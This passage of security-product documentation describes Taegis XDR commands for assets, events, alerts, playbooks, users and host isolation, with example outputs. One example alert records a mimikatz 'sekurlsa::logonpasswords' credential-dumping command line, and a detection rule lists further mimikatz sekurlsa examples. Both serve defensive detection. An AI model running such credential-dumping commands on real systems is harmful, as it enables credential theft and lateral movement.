'alert://priv:microsoft-atp-normalizer:96072:1770122493392:af7f112a-38e9-5416-911c-33b8e68684c4', 'alert://priv:microsoft-atp-normalizer:96072:1770295433079:d6028435-3086-5b9a-a7e1-8ce72b425962'], 'commandline': '"mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit', 'computer': {'domain': 'sci.local', 'name': 'sro-ki04', 'original_name': 'sro-ki04'}, 'computer_name': 'sro-ki04', 'enrichSummary': '"mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit', 'event_time_fidelity': 'MICRO', 'event_time_usec': '1770294838183690', 'host_id': '75d59114a4a74bff1faf9fb0f66aae97b7ff0478', 'host_program': {'access_time_usec': '1727682569786547', 'basename': 'mimikatz.exe', 'create_time_usec': '1727682569786547', 'file_hash': {'md5': 'f4e36ed080e6ea1e4537a4d09bd54b64', 'sha1': '03af176f4d8c878fbc43d9c5f00ba0153e4e9aad', 'sha256': '81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b'}, 'mod_time_us': '1727682569786547', 'path': 'C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe', 'size': '1350048'}, 'image_path': 'C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe', 'ingest': {'availability_time_usec': '1770295156374952', 'normalizer_source': 'INTERNAL', 'product': {'category': ['ENDPOINT'], 'name': 'DEFENDER', 'vendor': 'MICROSOFT'}, 'transport': 'AZURE_EVENT_HUB'}, 'ingest_time_usec': '1770295439234065', 'name': 'mimikatz.exe', 'normalizer': 'microsoft-atp-normalizer', 'original_data': '{"time":"2026-02-05T12:42:11.7890349Z","tenantId":"00000000-0000-0000-0000-000000000001","operationName":"Publish","category":"AdvancedHunting-AlertEvidence","_TimeReceivedBySvc":"2026-02-05T12:42:11.7560000Z","properties":{"Timestamp":"2026-02-05T12:33:58.2753093Z","AlertId":"da26dc44b6-3b0c-4b4a-91b0-a1f5cc7d0aac_1","EntityType":"Process","EvidenceRole":"Related","SHA1":"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad","SHA256":"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b","RemoteIP":null,"LocalIP":null,"RemoteUrl":null,"AccountName":null,"AccountDomain":null,"AccountSid":null,"AccountObjectId":null,"DeviceId":null,"ThreatFamily":null,"EvidenceDirection":null,"AdditionalFields":"{\\"ProcessId\\":\\"7260\\",\\"CommandLine\\":\\"\\\\\\"mimikatz.exe\\\\\\" privilege::debug sekurlsa::logonpasswords exit\\",\\"ElevationToken\\":\\"Default\\",\\"CreationTimeUtc\\":\\"2026-02-05T12:33:58.1836907Z\\",\\"ImageFile\\":{\\"$id\\":\\"2\\",\\"Directory\\":\\"C:\\\\\\\\Users\\\\\\\\tom.wall\\\\\\\\Documents\\\\\\\\mim\\\\\\\\mimi\\",\\"Name\\":\\"mimikatz.exe\\",\\"Host\\":{\\"$id\\":\\"3\\",\\"DnsDomain\\":\\"sci.local\\",\\"HostName\\":\\"sro-ki04\\",\\"NetBiosName\\":\\"sro-ki04.sci.local\\",\\"OSFamily\\":\\"Windows\\",\\"OSVersion\\":\\"10.0\\",\\"IsDomainJoined\\":true,\\"RemediationProviders\\":[{\\"RemediationState\\":\\"Active\\",\\"RemediationDate\\":\\"2026-02-05T12:42:10.8695415Z\\",\\"Type\\":\\"remediation-provider\\"}],\\"LastRemediationState\\":\\"Active\\",\\"ThreatAnalysisSummary\\":[{\\"AnalyzersResult\\":[],\\"Verdict\\":\\"Suspicious\\",\\"AnalysisDate\\":\\"2026-02-05T12:42:10.8695415Z\\"}],\\"LastVerdict\\":\\"Suspicious\\",\\"Asset\\":true,\\"DetailedRoles\\":[\\"PrimaryDevice\\"],\\"RbacScopes\\":{\\"ScopesPerType\\":{\\"MachineGroupIds\\":{\\"Mode\\":\\"Any\\",\\"Scopes\\":[\\"324\\"]},\\"Workloads\\":{\\"Mode\\":\\"All\\",\\"Scopes\\":[\\"Mdatp\\"]}}},\\"Type\\":\\"host\\",\\"LeadingHost\\":true,\\"Role\\":0,\\"MachineId\\":\\"75d59114a4a74bff1faf9fb0f66aae97b7ff0478\\",\\"MachineIdType\\":3,\\"HostMachineId\\":null,\\"DetectionStatus\\":\\"Detected\\",\\"SuspicionLevel\\":\\"Suspicious\\",\\"IsIoc\\":false,\\"MergeByKey\\":\\"xp8MwzuFesfpmQ1HPVhlEk9tgH8=\\",\\"MergeByKeyHex\\":\\"C69F0CC33B857AC7E9990D473D5865124F6D807F\\"},\\"SizeInBytes\\":1350048,\\"FileHashes\\":[{\\"$id\\":\\"4\\",\\"Algorithm\\":\\"SHA1\\",\\"Value\\":\\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\\",\\"Type\\":\\"filehash\\"},{\\"$id\\":\\"5\\",\\"Algorithm\\":\\"MD5\\",\\"Value\\":\\"f4e36ed080e6ea1e4537a4d09bd54b64\\",\\"Type\\":\\"filehash\\"},{\\"$id\\":\\"6\\",\\"Algorithm\\":\\"SHA256\\",\\"Value\\":\\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\\",\\"Type\\":\\"filehash\\"}],\\"CreatedTimeUtc\\":\\"2024-09-30T07:49:29.7865476Z\\",\\"Type\\":\\"file\\",\\"LsHash\\":\\"efdff97f5f5d55f6bfdea657db9ad957eeda67fd69a975ed6e6ebbfefda7575d957f9a66b9fa9aa6b569aaaae97eee95695d6fb67effeff6765f5bd5a6dbaba7\\",\\"IsPe\\":true,\\"LastAccessTimeUtc\\":\\"2024-09-30T07:49:29.7865476Z\\",\\"LastWriteTimeUtc\\":\\"2024-09-30T07:49:29.7865476Z\\",\\"Publisher\\":\\"gentilkiwi (Benjamin DELPY)\\",\\"KnownPrevalence\\":2,\\"FirstSeen\\":\\"2024-10-12T08:34:55.5252361\\"},\\"Account\\":{\\"$id\\":\\"7\\",\\"Name\\":\\"tom.wall\\",\\"NTDomain\\":\\"SCI\\",\\"UPNSuffix\\":\\"smithscogwheels.com\\",\\"Host\\":{\\"$ref\\":\\"3\\"},\\"Sid\\":\\"S-1-5-21-46304808-4088984431-2626083411-4998\\",\\"AadUserId\\":\\"00000000-0000-0000-0000-000000000002\\",\\"IsDomainJoined\\":true,\\"Asset\\":true,\\"Type\\":\\"account\\",\\"UserPrincipalName\\":\\"user4@example.com\\",\\"Role\\":0},\\"ParentProcess\\":{\\"$id\\":\\"8\\",\\"ProcessId\\":\\"2728\\",\\"CommandLine\\":\\"\\\\\\"powershell.EXE\\\\\\" -ExecutionPolicy unrestricted -File C:\\\\\\\\Users\\\\\\\\tom.wall\\\\\\\\Documents\\\\\\\\mim\\\\\\\\mimi.ps1\\",\\"CreationTimeUtc\\":\\"2026-02-05T12:33:56.4873894Z\\",\\"ImageFile\\":{\\"$id\\":\\"9\\",\\"Directory\\":\\"C:\\\\\\\\Windows\\\\\\\\System32\\\\\\\\WindowsPowerShell\\\\\\\\v1.0\\",\\"Name\\":\\"powershell.exe\\",\\"Host\\":{\\"$ref\\":\\"3\\"},\\"SizeInBytes\\":448000,\\"FileHashes\\":[{\\"$id\\":\\"10\\",\\"Algorithm\\":\\"SHA1\\",\\"Value\\":\\"6cbce4a295c163791b60fc23d285e6d84f28ee4c\\",\\"Type\\":\\"filehash\\"},{\\"$id\\":\\"11\\",\\"Algorithm\\":\\"MD5\\",\\"Value\\":\\"7353f60b1739074eb17c5f4dddefe239\\",\\"Type\\":\\"filehash\\"},{\\"$id\\":\\"12\\",\\"Algorithm\\":\\"SHA256\\",\\"Value\\":\\"de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c\\",\\"Type\\":\\"filehash\\"}],\\"CreatedTimeUtc\\":\\"2018-09-15T07:14:14.4547673Z\\",\\"Type\\":\\"file\\",\\"LsHash\\":\\"efebfeafdbd65a5eaba9a55f979aa95f9e6576b95fb5b5deff7bf66f9f56a65ee57f9fd5aafa5fa5a57f9e96fa6fffa9699f5fa5a5eeaff7b55e5fda659f5f66\\",\\"IsPe\\":true,\\"LastAccessTimeUtc\\":\\"2018-09-15T07:14:14.4547673Z\\",\\"LastWriteTimeUtc\\":\\"2018-09-15T07:14:14.4547673Z\\",\\"Publisher\\":\\"Microsoft Corporation\\",\\"KnownPrevalence\\":979675,\\"FirstSeen\\":\\"2024-08-14T11:59:31.8693523\\"},\\"Account\\":{\\"$id\\":\\"13\\",\\"Name\\":\\"tom.wall\\",\\"NTDomain\\":\\"SCI\\",\\"UPNSuffix\\":\\"smithscogwheels.com\\",\\"Host\\":{\\"$ref\\":\\"3\\"},\\"Sid\\":\\"S-1-5-21-46304808-4088984431-2626083411-4998\\",\\"AadUserId\\":\\"00000000-0000-0000-0000-000000000002\\",\\"IsDomainJoined\\":true,\\"Asset\\":true,\\"Type\\":\\"account\\",\\"UserPrincipalName\\":\\"user4@example.com\\",\\"Role\\":0},\\"Host\\":{\\"$ref\\":\\"3\\"},\\"CreatedTimeUtc\\":\\"2026-02-05T12:33:56.4873894Z\\",\\"Type\\":\\"process\\"},\\"Host\\":{\\"$ref\\":\\"3\\"},\\"CreatedTimeUtc\\":\\"2026-02-05T12:33:58.1836907Z\\",\\"RemediationProviders\\":[{\\"RemediationState\\":\\"Active\\",\\"RemediationDate\\":\\"2026-02-05T12:42:10.8695415Z\\",\\"Type\\":\\"remediation-provider\\"}],\\"LastRemediationState\\":\\"Active\\",\\"ThreatAnalysisSummary\\":[{\\"AnalyzersResult\\":[],\\"Verdict\\":\\"Suspicious\\",\\"AnalysisDate\\":\\"2026-02-05T12:42:10.8695415Z\\"}],\\"LastVerdict\\":\\"Suspicious\\",\\"RbacScopes\\":{\\"ScopesPerType\\":{\\"MachineGroupIds\\":{\\"Mode\\":\\"Any\\",\\"Scopes\\":[\\"324\\"]},\\"Workloads\\":{\\"Mode\\":\\"All\\",\\"Scopes\\":[\\"Mdatp\\"]}}},\\"Type\\":\\"process\\",\\"ReferenceId\\":\\"15542af7-bd35-43ad-8f7b-1b2de6fc0436:f6e84eb74a78\\",\\"DetectionStatus\\":\\"Detected\\",\\"SuspicionLevel\\":\\"Suspicious\\",\\"IsIoc\\":true,\\"Role\\":1,\\"MergeByKey\\":\\"O6k0i24l+UAoMgzUQU3KEnfAMz0=\\",\\"MergeByKeyHex\\":\\"3BA9348B6E25F94028320CD4414DCA1277C0333D\\"}","MachineGroup":null,"NetworkMessageId":null,"ServiceSource":"Microsoft Defender for Endpoint","FileName":"mimikatz.exe","FolderPath":"C:\\\\Users\\\\tom.wall\\\\Documents\\\\mim\\\\mimi","ProcessCommandLine":"\\"mimikatz.exe\\" privilege::debug sekurlsa::logonpasswords exit","EmailSubject":null,"ApplicationId":null,"Application":null,"DeviceName":null,"FileSize":1350048,"RegistryKey":null,"RegistryValueName":null,"RegistryValueData":null,"AccountUpn":null,"OAuthApplicationId":null,"Categories":"[\\"SuspiciousActivity\\"]","Title":"Potential human-operated malicious activity","AttackTechniques":"","DetectionSource":"EDR","Severity":"High","CloudResource":null,"CloudPlatform":"","ResourceType":null,"ResourceID":null,"SubscriptionId":""},"Tenant":"DefaultTenant"}', 'os': {'metaos': 'METAOS_WINDOWS', 'os': 'OS_WINDOWS'}, 'parent_commandline': '"powershell.EXE" -ExecutionPolicy unrestricted -File C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1', 'parent_create_time_usec': '1770294836487389', 'parent_image_path': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'parent_name': 'powershell.exe', 'parent_process_correlation_id': '75d59114a4a74bff1faf9fb0f66aae97b7ff0478:2728:1770294836487389', 'parent_process_id': '2728', 'parent_timewindow': '1770294836487389', 'parent_windows_sid': 'S-1-5-21-46304808-4088984431-2626083411-4998', 'process_correlation_id': '75d59114a4a74bff1faf9fb0f66aae97b7ff0478:7260:1770294838183690', 'process_create_time_usec': '1770294838183690', 'process_id': '7260', 'process_timewindow': '1770294838183690', 'program_hash': {'md5': 'f4e36ed080e6ea1e4537a4d09bd54b64', 'sha1': '03af176f4d8c878fbc43d9c5f00ba0153e4e9aad', 'sha256': '81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b'}, 'resource_id': 'event://priv:scwx.process:96072:1770294838183:0aeb5445-9d0d-5b96-ae83-0d8b3130f3b5', 'sensor_cpe': 'cpe:2.3:a:microsoft:atp:*:*:*:*:*:*:*:*', 'sensor_id': '75d59114a4a74bff1faf9fb0f66aae97b7ff0478', 'sensor_tenant': '00000000-0000-0000-0000-000000000001', 'sensor_type': 'ENDPOINT_MICROSOFT_ATP', 'tenant_id': '96072', 'user': {'domain': 'SCI', 'name': 'tom.wall', 'original_name': 'tom.wall'}, 'username': 'tom.wall', 'visibility': 'PRIVATE', 'windows_sid': 'S-1-5-21-46304808-4088984431-2626083411-4998'}} | alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8 | {'id': '375d0b2a-f805-43d6-b29c-98d7439e20a3'},<br/>{'id': 'c4d2df05-6707-46e9-b45d-3b7118992097'} | engine: {"name": "app:event-filter"}<br/>creator: {"detector": {"version": "v0.36.11", "detector_id": "app:event-filter"}, "rule": {"rule_id": "30753ea3-5172-4914-8590-39742f58dd15", "version": "sha1=d61a7e2aee66b97d79a7ae4f9f5e2b20f0dec84a-1740588683"}}<br/>title: Mimikatz Activity - sekurlsa<br/>description: A process event associated with a command line argument for the Mimikatz credential theft and lateral movement tool was identified. The presence of this activity may indicate that threat actors are attempting to steal credentials from this system.<br/><br/>Examples<br/>> mimikatz.exe sekurlsa::logonpasswords<br/>> mimikatz.exe sekurlsa::minidump<br/>> mimikatz.exe sekurlsa::wdigest<br/>confidence: 1<br/>severity: 0.99<br/>created_at: {"seconds": 1769776741} | Investigation closed in Taegis XDR with status: CLOSED_INCONCLUSIVE<br/><br/>Taegis XDR close reason: Closed from Cortex XSOAR docs test | ENDPOINT_MICROSOFT_ATP | OTHER | false | 96072 | [https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8](https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8) |

### taegis-fetch-assets

***
Search Taegis assets.

#### Base Command

`taegis-fetch-assets`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| page | Page number (0-based). | Optional |
| page_size | Number of assets to return per page. | Optional |
| endpoint_type | Filter by endpoint type. | Optional |
| host_id | Filter by host ID. | Optional |
| hostname | Filter by hostname. | Optional |
| investigation_id | Filter by investigation ID. | Optional |
| ip_address | Filter by IP address. | Optional |
| mac_address | Filter by MAC address. | Optional |
| os_family | Filter by OS family. | Optional |
| os_version | Filter by OS version. | Optional |
| sensor_version | Filter by sensor version. | Optional |
| username | Filter by username. | Optional |

#### Context Output

| **Path** | **Type** | **Description** |
| --- | --- | --- |
| TaegisXDR.Assets.id | String | The asset ID. |
| TaegisXDR.Assets.hostId | String | The host ID. |
| TaegisXDR.Assets.sensorId | String | The sensor ID. |
| TaegisXDR.Assets.hostnames.hostname | String | The asset hostnames. |
| TaegisXDR.Assets.endpointPlatform | String | The endpoint platform. |
| TaegisXDR.Assets.osFamily | String | The operating system family. |
| TaegisXDR.Assets.osVersion | String | The operating system version. |
| TaegisXDR.Assets.sensorVersion | String | The sensor version. |
| TaegisXDR.Assets.endpointType | String | The endpoint type. |
| TaegisXDR.Assets.createdAt | Date | The time the asset was created. |
| TaegisXDR.Assets.updatedAt | Date | The time the asset was last updated. |

### taegis-fetch-endpoint

***
Fetch endpoint isolation status and health information for an asset.

#### Base Command

`taegis-fetch-endpoint`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Asset/host ID. | Required |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-fetch-endpoint id="67f2ce00-8af0-40d3-b6fa-913014fabb8c"```

#### Context Example

```json
{
    "TaegisXDR": {
        "Endpoint": {
            "actualIsolationStatus": null,
            "allowedDomain": null,
            "desiredIsolationStatus": null,
            "firstConnectTime": null,
            "hostId": "352a57cea3664edd892eda3f74a087af",
            "hostName": null,
            "lastConnectAddress": null,
            "lastConnectTime": null,
            "moduleHealth": [
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Procwall"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Cyclorama"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Groundling"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Inspector Result"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Inspector Control"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Lacuna"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Authtap"
                },
                {
                    "enabled": "true",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Mukluk"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "FCM"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Entwine"
                },
                {
                    "enabled": "None",
                    "lastRunningTime": null,
                    "moduleDisplayName": "Hostel"
                }
            ],
            "sensorVersion": null
        }
    }
}
```

#### Human Readable Output

>### Taegis Endpoint
>
>|hostId|moduleHealth|
>|---|---|
>| 352a57cea3664edd892eda3f74a087af | {'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Procwall'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Cyclorama'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Groundling'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Inspector Result'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Inspector Control'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Lacuna'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Authtap'},<br/>{'enabled': 'true', 'lastRunningTime': None, 'moduleDisplayName': 'Mukluk'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'FCM'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Entwine'},<br/>{'enabled': 'None', 'lastRunningTime': None, 'moduleDisplayName': 'Hostel'} |

### taegis-fetch-events

***
This is a beta command, which lets you implement and test pre-release software. Since the command is beta, it might contain bugs. Updates to the command during the beta phase might include non-backward compatible features. We appreciate your feedback on the quality and usability of the command to help us identify issues, fix them, and continually improve. Fetches Taegis events using a CQL query string or a list of event IDs. Supports pagination via the next cursor token returned in results. If no cql_query is provided, defaults to "FROM * EARLIEST=-1m | head 50".

#### Base Command

`taegis-fetch-events`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| ids | A comma-separated list of event IDs to return. | Optional |
| cql_query | The Taegis CQL query string to use for searching events (e.g. "FROM process EARLIEST=-1d | head 10"). If not defined, defaults to "FROM * EARLIEST=-1m | head 50". | Optional |
| limit | The maximum number of events to return. For standard CQL searches, the limit is passed as a GraphQL variable. For user-provided queries, embed the limit directly in the CQL string (e.g., "| head 100"). | Optional |
| offset | The number of events to skip before returning results. | Optional |
| next | The pagination cursor token returned from a previous taegis-fetch-events call. Use this to retrieve the next page of results. | Optional |
| fields | The fields to return from the query. | Optional |
| tenant_id | The tenant to run against if using an MSP. If no tenant is provided, the tenant of the generated credentials is used. | Optional |

#### Context Output

| **Path** | **Type** | **Description** |
| --- | --- | --- |
| TaegisXDR.Events.id | String | The unique identifier of the event. |
| TaegisXDR.Events.metadata.event_type | String | The type of event (e.g., process, netflow, dnsquery). |
| TaegisXDR.Events.metadata.event_time | String | The timestamp when the event occurred. |
| TaegisXDR.Events.metadata.tenant_id | String | The tenant ID associated with the event. |
| TaegisXDR.Events.metadata.sensor_id | String | The sensor ID that generated the event. |
| TaegisXDR.Events.parent_process_id | String | The parent process ID associated with the event (process events). |
| TaegisXDR.Events.image_path | String | The image/executable path associated with the event (process events). |
| TaegisXDR.Events.commandline | String | The command line string associated with the event (process events). |
| TaegisXDR.Events.username | String | The username associated with the event. |
| TaegisXDR.Events.source_ip | String | The source IP address (netflow events). |
| TaegisXDR.Events.destination_ip | String | The destination IP address (netflow events). |
| TaegisXDR.Events.destination_port | Number | The destination port number (netflow events). |
| TaegisXDR.Events.protocol | String | The network protocol (netflow events). |
| TaegisXDR.Events.next | String | The pagination cursor token for retrieving the next page of results. |

### taegis-fetch-investigation-alerts

***
Fetch alerts associated with an investigation.

#### Base Command

`taegis-fetch-investigation-alerts`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |
| page | Page number (0-based). | Optional |
| page_size | Number of alerts to return per page. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-fetch-investigation-alerts id="c4d2df05-6707-46e9-b45d-3b7118992097" page=0 page_size=5```

#### Context Example

```json
{
    "TaegisXDR": {
        "InvestigationAlerts": [
            {
                "id": "alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8",
                "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8"
            },
            {
                "id": "alert://priv:event-filter:96072:1769628922479:6023c581-b0ca-520d-81fe-2ad0c11070c5",
                "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769628922479:6023c581-b0ca-520d-81fe-2ad0c11070c5"
            },
            {
                "id": "alert://priv:event-filter:96072:1769627150653:8f6d4d07-eae9-515f-a32c-3db73ce7d3aa",
                "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769627150653:8f6d4d07-eae9-515f-a32c-3db73ce7d3aa"
            },
            {
                "id": "alert://priv:microsoft-atp-normalizer:96072:1769604149937:393e20ce-aa28-5dc7-b4c0-97b66920ca8e",
                "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:microsoft-atp-normalizer:96072:1769604149937:393e20ce-aa28-5dc7-b4c0-97b66920ca8e"
            },
            {
                "id": "alert://priv:tactic-detector:96072:1768878086620:4da525c5-2313-52c8-8c78-8969ea0a3354",
                "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:tactic-detector:96072:1768878086620:4da525c5-2313-52c8-8c78-8969ea0a3354"
            }
        ]
    }
}
```

#### Human Readable Output

>### Taegis Investigation Alerts
>
>|id|url|
>|---|---|
>| alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8 | [https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8](https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8) |
>| alert://priv:event-filter:96072:1769628922479:6023c581-b0ca-520d-81fe-2ad0c11070c5 | [https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769628922479:6023c581-b0ca-520d-81fe-2ad0c11070c5](https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769628922479:6023c581-b0ca-520d-81fe-2ad0c11070c5) |
>| alert://priv:event-filter:96072:1769627150653:8f6d4d07-eae9-515f-a32c-3db73ce7d3aa | [https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769627150653:8f6d4d07-eae9-515f-a32c-3db73ce7d3aa](https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769627150653:8f6d4d07-eae9-515f-a32c-3db73ce7d3aa) |
>| alert://priv:microsoft-atp-normalizer:96072:1769604149937:393e20ce-aa28-5dc7-b4c0-97b66920ca8e | [https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:microsoft-atp-normalizer:96072:1769604149937:393e20ce-aa28-5dc7-b4c0-97b66920ca8e](https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:microsoft-atp-normalizer:96072:1769604149937:393e20ce-aa28-5dc7-b4c0-97b66920ca8e) |
>| alert://priv:tactic-detector:96072:1768878086620:4da525c5-2313-52c8-8c78-8969ea0a3354 | [https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:tactic-detector:96072:1768878086620:4da525c5-2313-52c8-8c78-8969ea0a3354](https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:tactic-detector:96072:1768878086620:4da525c5-2313-52c8-8c78-8969ea0a3354) |

### taegis-fetch-playbook-execution

***
Fetch a playbook execution by ID.

#### Base Command

`taegis-fetch-playbook-execution`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Playbook execution ID. | Required |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-fetch-playbook-execution id="UGxheWJvb2tFeGVjdXRpb246M2JjNTNkM2QtMjNkMy00OGVjLWI4YjctMzAxMmU0ODhmZmZl"```

#### Context Example

```json
{
    "TaegisXDR": {
        "PlaybookExecution": {
            "createdAt": "2026-12-15T23:45:43.967739Z",
            "executionTime": 10659,
            "id": "UGxheWJvb2tFeGVjdXRpb246M2JjNTNkM2QtMjNkMy00OGVjLWI4YjctMzAxMmU0ODhmZmZl",
            "inputs": {},
            "instance": {
                "name": "Isolate Host - Simulation",
                "playbook": {
                    "name": "Taegis.EntityIsolateHost"
                }
            },
            "outputs": {
                "results": [
                    {
                        "connections": [
                            "SentinelOne - Simulation"
                        ],
                        "outputs": {
                            "details": {
                                "host": {
                                    "extendedProperties": null,
                                    "hostname": "PCNL0009.sci.local",
                                    "id": ""
                                }
                            },
                            "error": {
                                "message": ""
                            },
                            "message": "Host isolated",
                            "success": true
                        },
                        "playbook": "Taegis.Isolate_Host_SentinelOne_XDR",
                        "playbook_title": "Isolate Host SentinelOne",
                        "playbook_version": "1.1.7"
                    }
                ]
            },
            "state": "Completed",
            "updatedAt": "2026-12-15T23:45:54.652038Z",
            "url": "https://ctpx.secureworks.com/automations/playbook-executions/UGxheWJvb2tFeGVjdXRpb246M2JjNTNkM2QtMjNkMy00OGVjLWI4YjctMzAxMmU0ODhmZmZl"
        }
    }
}
```

#### Human Readable Output

>### Taegis Playbook Execution
>
>|createdAt|executionTime|id|instance|outputs|state|updatedAt|url|
>|---|---|---|---|---|---|---|---|
>| 2026-12-15T23:45:43.967739Z | 10659 | UGxheWJvb2tFeGVjdXRpb246M2JjNTNkM2QtMjNkMy00OGVjLWI4YjctMzAxMmU0ODhmZmZl | name: Isolate Host - Simulation<br/>playbook: {"name": "Taegis.EntityIsolateHost"} | results: {'connections': ['SentinelOne - Simulation'], 'outputs': {'details': {'host': {'extendedProperties': [], 'hostname': 'PCNL0009.sci.local', 'id': ''}}, 'error': {'message': ''}, 'message': 'Host isolated', 'success': True}, 'playbook': 'Taegis.Isolate_Host_SentinelOne_XDR', 'playbook_title': 'Isolate Host SentinelOne', 'playbook_version': '1.1.7'} | Completed | 2026-12-15T23:45:54.652038Z | [https:<span>//</span>ctpx.secureworks.com/automations/playbook-executions/UGxheWJvb2tFeGVjdXRpb246M2JjNTNkM2QtMjNkMy00OGVjLWI4YjctMzAxMmU0ODhmZmZl](https:<span>//</span>ctpx.secureworks.com/automations/playbook-executions/UGxheWJvb2tFeGVjdXRpb246M2JjNTNkM2QtMjNkMy00OGVjLWI4YjctMzAxMmU0ODhmZmZl) |

### taegis-fetch-users

***
Fetch Taegis tenant users by ID or by search filters.

#### Base Command

`taegis-fetch-users`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Taegis user ID in 'auth0\|...' format. If provided, other filters are ignored. | Optional |
| email | Filter by email address. | Optional |
| status | Filter by user status. | Optional |
| page | Page number (0-based). | Optional |
| page_size | Number of users to return per page. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-fetch-users email="user5@example.com"```

#### Context Example

```json
{
    "TaegisXDR": {
        "Users": {
            "email": "user5@example.com",
            "family_name": "User",
            "given_name": "Demo",
            "status": "Registered",
            "user_id": "auth0|64c22aeb37f49fb807b500cc"
        }
    }
}
```

#### Human Readable Output

>### Taegis Users
>
>|email|family_name|given_name|status|user_id|
>|---|---|---|---|---|
>| user5@example.com | User | Demo | Registered | auth0\|64c22aeb37f49fb807b500cc |

### taegis-isolate-asset

***
Isolate an asset/endpoint in Taegis. Supports endpoints running the Taegis (Red Cloak) agent only. For third-party EDR endpoints (for example SentinelOne), use taegis-execute-playbook with the playbook instance ID of that vendor's isolation action.

#### Base Command

`taegis-isolate-asset`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Asset ID to isolate. | Required |
| reason | Reason for isolating the asset. | Required |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-isolate-asset id="4afb1e71-84df-4450-96c8-4d8a9fc6f07e" reason="XSOAR docs generation test"```

#### Context Example

```json
{
    "TaegisXDR": {
        "AssetIsolation": {
            "id": "4afb1e71-84df-4450-96c8-4d8a9fc6f07e"
        }
    }
}
```

#### Human Readable Output

>### Taegis Asset Isolation
>
>|id|
>|---|
>| 4afb1e71-84df-4450-96c8-4d8a9fc6f07e |
